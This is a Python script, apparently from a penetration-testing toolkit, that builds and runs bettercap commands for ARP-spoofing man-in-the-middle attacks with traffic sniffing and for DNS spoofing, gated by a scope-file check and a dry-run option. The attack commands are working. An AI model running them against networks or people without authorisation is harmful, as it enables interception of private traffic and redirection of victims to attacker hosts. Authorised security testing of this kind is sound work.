#!/usr/bin/env python3
"""mitm.py — bettercap MITM / DNS-spoof command builders (OWN network only).

usage:
    python3 mitm.py --arp --iface wlan1 --victim 192.168.31.9 \
        --gateway 192.168.31.1 --duration 60
    python3 mitm.py --dns --iface wlan1 --domains example.lan \
        --address 192.168.31.192 --duration 60
"""
import argparse
import json
import shutil
import subprocess
import sys

import scope


def bettercap_arp(iface, victim, gateway, duration=60):
    return ["timeout", str(duration), "bettercap", "-iface", iface, "-eval",
            (f"set arp.spoof.targets {victim}; "
             f"set arp.spoof.fullduplex true; "
             f"arp.spoof on; net.sniff on")]


def bettercap_dns(iface, domains, address, duration=60):
    return ["timeout", str(duration), "bettercap", "-iface", iface, "-eval",
            (f"set dns.spoof.domains {domains}; "
             f"set dns.spoof.address {address}; "
             f"dns.spoof on")]


def bettercap_available():
    return shutil.which("bettercap") is not None


def scope_check(targets, scope_path="scope.json"):
    for target in targets:
        if not target:
            continue
        ok, reason = scope.require(target, "mitm", scope_path)
        if not ok:
            return False, reason
    return True, "ok"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--arp", action="store_true")
    ap.add_argument("--dns", action="store_true")
    ap.add_argument("--iface", default="wlan1")
    ap.add_argument("--victim")
    ap.add_argument("--gateway")
    ap.add_argument("--domains")
    ap.add_argument("--address")
    ap.add_argument("--duration", type=int, default=60)
    ap.add_argument("--scope", default="scope.json")
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    if not bettercap_available():
        sys.exit("bettercap не установлен")

    if args.arp:
        if not (args.victim and args.gateway):
            sys.exit("нужны --victim и --gateway")
        ok, reason = scope_check([args.victim, args.gateway], args.scope)
        if not ok:
            print(json.dumps({"status": "refused", "reason": reason},
                             ensure_ascii=False))
            sys.exit(2)
        cmd = bettercap_arp(args.iface, args.victim, args.gateway,
                            args.duration)
    elif args.dns:
        if not (args.domains and args.address):
            sys.exit("нужны --domains и --address")
        ok, reason = scope_check([args.address], args.scope)
        if not ok:
            print(json.dumps({"status": "refused", "reason": reason},
                             ensure_ascii=False))
            sys.exit(2)
        cmd = bettercap_dns(args.iface, args.domains, args.address,
                            args.duration)
    else:
        ap.print_help()
        return

    print(json.dumps({"cmd": " ".join(cmd)}, ensure_ascii=False))
    if args.dry_run:
        return
    sys.exit(subprocess.call(cmd))


if __name__ == "__main__":
    main()
